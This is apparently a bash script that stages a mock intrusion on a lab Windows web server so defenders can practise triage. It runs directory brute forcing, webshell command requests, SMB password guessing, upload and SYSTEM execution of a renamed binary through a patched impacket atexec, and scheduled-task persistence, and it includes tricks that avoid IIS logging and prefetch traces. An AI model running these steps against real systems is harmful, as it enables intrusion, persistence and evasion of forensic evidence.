#!/usr/bin/env bash
# The walkthrough's staged attack on WEB01. Run inside ATK01, after
# Stage-Web01Local.ps1 on WEB01 says the binary copy is ready:
#
#   bash stage.sh
#
# Harmless throughout: the "webshell" is a page of fixed text, and the "tool" is
# WEB01's own whoami.exe under another name. Prints the UTC time of each step,
# and stops at the first one that does not do what the story needs.
set -euo pipefail

readonly GATEWAY=10.200.200.1
readonly TARGET=10.200.200.70
readonly SITE_HOST=acme.local
readonly SITE=http://$SITE_HOST
# svc_backup's, the same as in Config/TriageLab.psd1. Public on purpose: it opens
# nothing outside the lab. No "@", ":" or "/", which impacket would read as part
# of its user:password@target.
readonly PASSWORD=Winter-2026
readonly EXAMPLES=/usr/share/doc/python3-impacket/examples
readonly TOOL=svch0st.exe
readonly TASK='\Microsoft\Windows\Maintenance\SvcHealth'
readonly WORK_DIR=$HOME/stage

say() { printf '%s  %s\n' "$(date -u +%Y-%m-%dT%H:%M:%SZ)" "$*"; }
die() { say "error: $*" >&2; exit 1; }

# request <expected status> <path and query>
request() {
  local status
  status=$(curl -s --resolve "$SITE_HOST:80:$TARGET" -o /dev/null -w '%{http_code}' --max-time 60 "$SITE$2") || die "no answer to GET $2"
  say "GET $2 -> $status"
  [[ $1 == any || $status == "$1" ]] || die "expected $1"
}

# smb <user> <password> <smbclient.py command>...; prints the tool's output.
# impacket exits 0 even when it fails, so callers check that output.
smb() {
  local user=$1 password=$2
  shift 2
  printf '%s\n' "$@" >commands.txt
  python3 "$EXAMPLES/smbclient.py" -inputfile commands.txt "$user:$password@$TARGET" </dev/null 2>&1 || true
}

run_on_target() {
  python3 atexec.py "svc_backup:$PASSWORD@$TARGET" "$1" </dev/null 2>&1 || true
}

[[ $# -eq 0 ]] || die "usage: stage.sh"
[[ $(hostname) == ATK01 ]] || die "this runs inside ATK01 only"
[[ $(ip -4 route show default | awk '{print $3}') == "$GATEWAY" ]] || die "the default gateway is not $GATEWAY"
# A bare connection, which leaves no line in WEB01's IIS log.
timeout 10 bash -c "</dev/tcp/$TARGET/80" 2>/dev/null || die "WEB01 does not answer on $TARGET: run Reset-TriageLab.ps1 on the host"
for script in smbclient.py atexec.py; do
  [[ -f $EXAMPLES/$script ]] || die "$EXAMPLES/$script not found: run setup.sh first"
done

mkdir -p "$WORK_DIR"
cd "$WORK_DIR"
# Windows writes no prefetch file for what a task runs at impacket's low priority 7;
# 4 is normal.
sed 's#<Priority>7</Priority>#<Priority>4</Priority>#' "$EXAMPLES/atexec.py" >atexec.py
grep -q '<Priority>4</Priority>' atexec.py || die "atexec.py has no task priority to change"

say "1. Recon and directory brute force"
request 200 /
for path in robots.txt admin/ administrator/ login.aspx backup/ backup.zip old/ test/ dev/ api/ config/ \
  web.config .git/HEAD .env phpinfo.php cmd.aspx shell.aspx images/ files/ upload/ uploads/ \
  products.html about.html contact.html; do
  request any "/$path"
  sleep 0.3
done

say "   Webshell"
request 200 /uploads/help.aspx
for command in whoami 'ipconfig+/all' 'net+user' 'net+localgroup+administrators' 'tasklist+/v' \
  'cmd.exe+/c+dir+C:%5Cinetpub'; do
  request 200 "/uploads/help.aspx?cmd=$command"
  sleep 4
done

say "2. Password guessing over SMB: 40 failures"
for attempt in $(seq 1 20); do
  for user in svc_backup administrator; do
    output=$(smb "$user" "Wrong-guess-$attempt" exit)
    [[ $output == *STATUS_LOGON_FAILURE* ]] || die "expected a logon failure for $user, got: $output"
    say "$user: logon failure $attempt of 20"
  done
done
output=$(smb svc_backup "$PASSWORD" shares exit)
[[ $output == *'C$'* ]] || die "svc_backup could not log on: $output"
say "svc_backup: logged on"

say "3. Upload and run the tool"
output=$(smb svc_backup "$PASSWORD" 'use C$' 'cd /LabStage' 'get whoami.exe' exit)
[[ -s whoami.exe ]] || die "could not fetch C:\\LabStage\\whoami.exe (run Stage-Web01Local.ps1 first): $output"
cp whoami.exe "$TOOL"
output=$(smb svc_backup "$PASSWORD" 'use C$' 'cd /Users/Public' "put $TOOL" "ls $TOOL" exit)
grep -q "^ *-rw.* $TOOL" <<<"$output" || die "the upload failed: $output"
say "uploaded C:\\Users\\Public\\$TOOL"
output=$(run_on_target "C:\\Users\\Public\\$TOOL")
grep -qi 'nt authority\\system' <<<"$output" || die "the tool did not run: $output"
say "ran C:\\Users\\Public\\$TOOL as SYSTEM"

say "4. Persistence: a scheduled task at logon"
output=$(run_on_target "schtasks /create /tn $TASK /tr C:\\Users\\Public\\$TOOL /sc onlogon /ru SYSTEM /f")
grep -q SUCCESS <<<"$output" || die "the task was not created: $output"
say "created $TASK"

say "Done"
